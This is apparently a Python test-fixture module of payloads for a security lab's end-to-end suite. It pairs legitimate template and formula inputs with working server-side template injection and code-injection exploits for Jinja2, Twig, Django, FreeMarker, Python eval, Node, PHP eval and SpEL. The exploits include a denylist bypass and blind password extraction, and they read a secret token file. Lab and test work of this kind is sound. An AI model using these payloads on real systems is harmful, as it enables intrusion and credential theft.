"""Payloads for the end-to-end suite.

Every exploit here was first run against the real lab workers by their regression suites
(services/worker-*/tests) and is the one quoted in the lab's walkthrough.
"""

TOKEN_PATH = "/srv/worker/secrets/node-token"

# SSTI-01 invoice note (Jinja2) ------------------------------------------------------------------------------
INVOICE = "INV-2026-0142"
NOTE_LEGIT = "Thank you for your order. Deliveries for December ship from the Bristol hub."


def note_exploit(a: int, b: int) -> str:
    return "{{%d*%d}}" % (a, b)


# SSTI-02 e-mail template preview (Twig) --------------------------------------------------------------------
MAIL_SUBJECT_LEGIT = "Reminder: invoice {invoice.number} is due on {invoice.due_date}"
MAIL_BODY_LEGIT = ("Hi {customer.first_name},\n\nThis is a friendly reminder that invoice {invoice.number} for "
                   "{invoice.currency} {invoice.total} is due on {invoice.due_date}.\n\nKind regards,\n"
                   "{sender.name}\n{sender.company}")
MAIL_FINGERPRINT = "{{7*'7'}}"           # Twig: 49 (Jinja2 would print 7777777)


def mail_exploit(a: int, b: int) -> str:
    return "{{ %d*%d }}" % (a, b)


# SSTI-03 report layout (Django) ----------------------------------------------------------------------------
REPORT_HEADER_LEGIT = ("<h1>{{ report.title }}</h1><p>{{ org.name }} &middot; {{ report.period }} &middot; "
                       "{{ report.row_count }} rows</p>")
REPORT_FOOTER_LEGIT = "Generated {{ report.generated_at }} by {{ report.owner|default:\"NexaFlow\" }}"
REPORT_DISCOVER = "{{ org.integrations }}"
REPORT_EXPLOIT = "{{ org.integrations.erp.api_key }}"

# SSTI-04 workflow notification, blind (Jinja2) -------------------------------------------------------------
NOTIFY_SUBJECT = "Approval needed: {{ request.number }} ({{ request.vendor }})"
NOTIFY_BODY_LEGIT = ("Hello {{ approver.full_name }},\n\n{{ request.requester }} submitted {{ request.number }} for "
                     "{{ request.currency }} {{ request.amount }} ({{ request.vendor }}).\n"
                     "{% if request.amount > 10000 %}This request needs your approval today.\n{% endif %}\n"
                     "{{ tenant.name }} - {{ tenant.support_email }}")
NOTIFY_TRUE = "{% if 7*7 == 49 %}x{% endif %}"
NOTIFY_FALSE = "{% if 7*7 == 50 %}x{% endif %}"
RELAY_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"


def notify_le(index: int, char: str) -> str:
    """True ("sent") when password[index] <= char: a binary search needs ~6 requests per character."""
    return "{%% if tenant.mail_relay.password[%d] <= '%s' %%}x{%% endif %%}" % (index, char)


def notify_eq(index: int, char: str) -> str:
    return "{%% if tenant.mail_relay.password[%d] == '%s' %%}x{%% endif %%}" % (index, char)


# SSTI-05 customer document export, blind timing (FreeMarker) ----------------------------------------------
DOC_BODY_LEGIT = ("Dear ${customer.contact_name},\n\nThank you for choosing Kestrel Ridge Distribution. Please find "
                  "our updated service schedule for ${customer.name} in ${customer.city} enclosed.\n\n"
                  "Kind regards,\n${sender.full_name}\n${sender.title}, ${sender.company}")
DOC_DELAY = "<#list 1..13000 as a><#list 1..13000 as b></#list></#list>"     # ~6.3 s at 0.5 CPU

# SSTI-06 contract layout (FreeMarker) ---------------------------------------------------------------------
LAYOUT_LEGIT = ("<p>${contract.number}: ${customer.name?upper_case}, term ${contract.term_months} months.</p>"
                "<#if contract.term_months gt 12><p>Multi-year agreement.</p></#if>")
LAYOUT_EXPLOIT = ('<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>'
                  '${oc("java.util.Scanner", oc("java.io.File","' + TOKEN_PATH + '")).next()}')

# SSTI-07 campaign e-mail (Twig sandbox + helper) ---------------------------------------------------------
CAMPAIGN_SUBJECT = "{{ contact.first_name|default('Hello') }}, your winter offer"
CAMPAIGN_LEGIT = ("<p>Hi {{ contact.first_name|default('there') }},</p><p>Use code {{ offer.code|upper }} for "
                  "{{ offer.discount }}% off.</p><img src=\"{{ asset_url('logo-email.png') }}\" alt=\"\">")
CAMPAIGN_SANDBOX_PROBE = "{{ ['a']|map('trim')|join }}"
CAMPAIGN_EXPLOIT = "{{ fn('file_get_contents', '" + TOKEN_PATH + "') }}"

# SSTI-08 support macro (Jinja2 + denylist) ----------------------------------------------------------------
MACRO_LEGIT = ("Hi {{ ticket.contact_first_name }},\n\nThanks for contacting us about \"{{ ticket.subject }}\" "
               "({{ ticket.number }}).\n{% if ticket.priority == 'High' %}We have escalated this ticket."
               "{% else %}We will update you within one business day.{% endif %}\n\nKind regards,\n"
               "{{ agent.full_name }}")
MACRO_BLOCKED = "{{ ''.__class__ }}"
MACRO_EXPLOIT = (
    "{% for c in ()|attr('\\x5f\\x5fclass\\x5f\\x5f')|attr('\\x5f\\x5fbase\\x5f\\x5f')|attr('\\x5f\\x5fsubclasses\\x5f\\x5f')() %}"
    "{% if c|attr('\\x5f\\x5fname\\x5f\\x5f') == 'catch_warnings' %}"
    "{{ (c|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f'))['\\x5f\\x5fbuiltins\\x5f\\x5f']['open']"
    "('" + TOKEN_PATH + "').read() }}{% endif %}{% endfor %}")

# CI-01 pricing rule (Python eval) -------------------------------------------------------------------------
PRICING_QUOTE = {"subtotal": "18450", "quantity": "60", "segment": "Gold", "region": "EMEA", "years": "7"}
PRICING_LEGIT = "subtotal * 0.05 if customer.segment == 'Gold' else 0"     # 922.50
PRICING_EXPLOIT = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
                   "._module.__builtins__['open']('" + TOKEN_PATH + "').read()")

# CI-02 intake form validation rule (Node new Function) ----------------------------------------------------
FORM_ID, FIELD_ID = 2, 12
RULE_LEGIT = "value.trim().length >= 3"
RULE_EXPLOIT = "process.mainModule.require('fs').readFileSync('" + TOKEN_PATH + "','utf8')"

# CI-03 calculated report column (PHP eval) ----------------------------------------------------------------
REPORT_ID = 2
FORMULA_LEGIT = "round({amount} * 0.2, 2)"
FORMULA_EXPLOIT = "file_get_contents('" + TOKEN_PATH + "')"

# CI-04 approval routing condition (SpEL) -------------------------------------------------------------------
ROUTING_REQUEST = {"amount": "32000", "department": "Finance", "cost_center": "FIN-110", "vendor": "Northgate Audit LLP",
                   "category": "Professional services"}
CONDITION_LEGIT = "amount > 25000 and department == 'Finance'"
CONDITION_EXPLOIT = "T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('" + TOKEN_PATH + "'))"

# CI-05 automation script (Node vm), multi-stage -----------------------------------------------------------
AUTOMATION_LEGIT = ("log(`Payment of ${record.amount} ${record.currency} received for ${record.invoice_number}`);\n"
                    "actions.tag('paid-in-full');\nactions.notify('finance', 'payment-received');")
AUTOMATION_EXPLOIT = ("const p = log.constructor.constructor('return process')();\n"
                      "log(p.mainModule.require('fs').readFileSync('" + TOKEN_PATH + "', 'utf8'));")
PAY_INVOICE = "INV-2026-0157"
